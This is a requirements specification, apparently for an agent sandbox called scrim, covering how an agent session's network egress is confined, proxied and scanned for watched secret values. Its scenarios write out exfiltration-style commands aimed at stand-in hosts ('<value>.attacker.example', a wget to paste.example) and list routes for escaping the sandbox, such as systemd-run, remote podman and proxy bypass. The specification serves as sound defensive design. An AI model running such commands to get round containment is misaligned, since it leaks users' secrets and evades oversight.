## ADDED Requirements

### Requirement: Session egress network

With `run.network: scrim`, and with `auto` (the default) on Linux where the namespace helper can
create a network namespace, `scrim run` SHALL start the agent in a network namespace whose only way
out is scrim: TCP to any address but scrim's listeners SHALL be redirected to a listener `scrim
run` serves, DNS to a resolver it serves, and other UDP and ICMP SHALL be refused.

#### Scenario: Client ignores the proxy variables

- **WHEN** a program in the session runs `curl --noproxy '*' https://api.example`
- **THEN** the connection reaches scrim's forward proxy, which intercepts it as `api.example` and
  scans it like a proxied request

#### Scenario: No user namespaces

- **WHEN** the host forbids unprivileged user namespaces and `run.network` is `auto`
- **THEN** the agent starts with `open` and the protections lines say that egress is not enforced

### Requirement: Session egress network fallback

If the namespace, its routes, its packet filter or a listener cannot be set up, `scrim run` SHALL
refuse to start the agent under `run.network: scrim`, and under `auto` SHALL start it with `open`
and say so in its protections lines. The packet filter SHALL be read back after it is installed
and before the routes are added, so a table the kernel did not keep counts as not set up and never
leaves the session with routes but no redirect.

#### Scenario: Packet filter refused

- **WHEN** the kernel refuses the nftables table and `run.network` is `scrim`
- **THEN** `scrim run` exits 125 naming the cause

#### Scenario: Packet filter dropped without an error

- **WHEN** the kernel aborts the nftables batch because a module it needs cannot be loaded, and the
  netlink library reports success, and `run.network` is `auto`
- **THEN** the agent starts with `open`, the protections line names the missing table and the
  modules it needs, and no connection from the session hangs

### Requirement: Redirected connections

`scrim run` SHALL hand each redirected connection to the forward proxy as a `CONNECT` to its
original destination with the session's credentials and `X-Scrim-Egress: redirected`. The forward
proxy SHALL honour the header only on a request that proves a session token, SHALL intercept TLS
by its server name and HTTP by its `Host`, scanning both like proxied requests, and SHALL treat
anything else as a connection it cannot read.

#### Scenario: Plain HTTP by address

- **WHEN** a program connects to `203.0.113.7:80` and sends `GET / HTTP/1.1` with `Host:
  example.test` carrying a watched value in the query
- **THEN** the request is decided as an egress of that value toward `example.test`

#### Scenario: Forged header

- **WHEN** a client without a session token sends `CONNECT` with `X-Scrim-Egress: redirected`
- **THEN** the header is ignored and the `CONNECT` is served as an ordinary one

### Requirement: Session DNS

`scrim run` SHALL resolve the session's DNS queries through the host's resolvers and SHALL answer
`REFUSED`, with an audit entry, a query whose name holds a watched value in a form the data plane
guard reads. If the check cannot be made, the query SHALL be refused.

#### Scenario: Value in a name

- **WHEN** a program looks up `<value>.attacker.example`
- **THEN** the lookup fails and no resolver outside the session receives the name

### Requirement: Connections scrim cannot read

A redirected connection that is neither TLS scrim can intercept nor HTTP SHALL be relayed when its
address is private (RFC 1918, `100.64.0.0/10`, link-local, `fc00::/7`), and decided as
`egress.raw` toward any other address, this host's loopback included (change
`session-network-loopback`). After a client refused scrim's certificate for a host, later
redirected TLS connections to it SHALL be treated as unreadable.

#### Scenario: Local database

- **WHEN** a program in the session runs `psql` against `localhost:5432`, where a database published
  by a container outside the session listens
- **THEN** an `egress.raw` approval names `connection://localhost:5432` once, and with "Always" later
  connections to that port go through without asking

#### Scenario: Database on the LAN

- **WHEN** a program in the session runs `psql` against `10.0.0.5:5432`
- **THEN** the connection reaches it without an ask

#### Scenario: ssh to a forge

- **WHEN** `git push` over ssh connects to `github.com:22` for the first time
- **THEN** an `egress.raw` approval names `github.com:22`, and with "Always" later connections there
  go through without asking

#### Scenario: Server in the session

- **WHEN** the agent starts a server on port 3000 in the session and a test in the session fetches
  `http://localhost:3000`
- **THEN** the test reaches the server in the session, not the host

### Requirement: Session cannot start processes outside it

In the `scrim` and `proxy-only` networks `scrim run` SHALL mask, for the agent, the Unix sockets
through which a process can have commands run or connections opened outside the session (the
session bus, the systemd user manager, container engines, terminal multiplexers, editor servers,
ssh control sockets, agent sockets other than scrim's, the host's resolvers and display servers).
The protections lines SHALL name what stays open.

#### Scenario: systemd-run

- **WHEN** a program in the session runs `systemd-run --user sh -c 'curl ...'`
- **THEN** it fails to reach the user manager and nothing runs outside the session

### Requirement: Rootless podman in the session

In the `scrim` network, when the user has subordinate ID ranges, `scrim run` SHALL map them into the
session's user namespace and SHALL let rootless podman run in the session, with a store of the
session and its connections redirected to scrim like any other. Without ranges the protections
lines SHALL say that podman is unavailable in the session.

#### Scenario: Session store removed

- **WHEN** a session that pulled an image and ran a container ends
- **THEN** the session's containers, images and storage are removed

#### Scenario: Container sends a value

- **WHEN** a program in the session runs `podman run --rm alpine wget -O- http://paste.example/?v=<value>`
- **THEN** the container starts and its request is decided as an egress of that value

#### Scenario: HTTPS from a container

- **WHEN** a container started in the session fetches `https://api.example` with a client that reads
  the system trust bundle
- **THEN** it trusts scrim's certificate through the session bundle mounted in the container, and the
  request is scanned

#### Scenario: Remote podman

- **WHEN** a program in the session runs `podman --remote ps`
- **THEN** it fails: the user's podman socket is masked
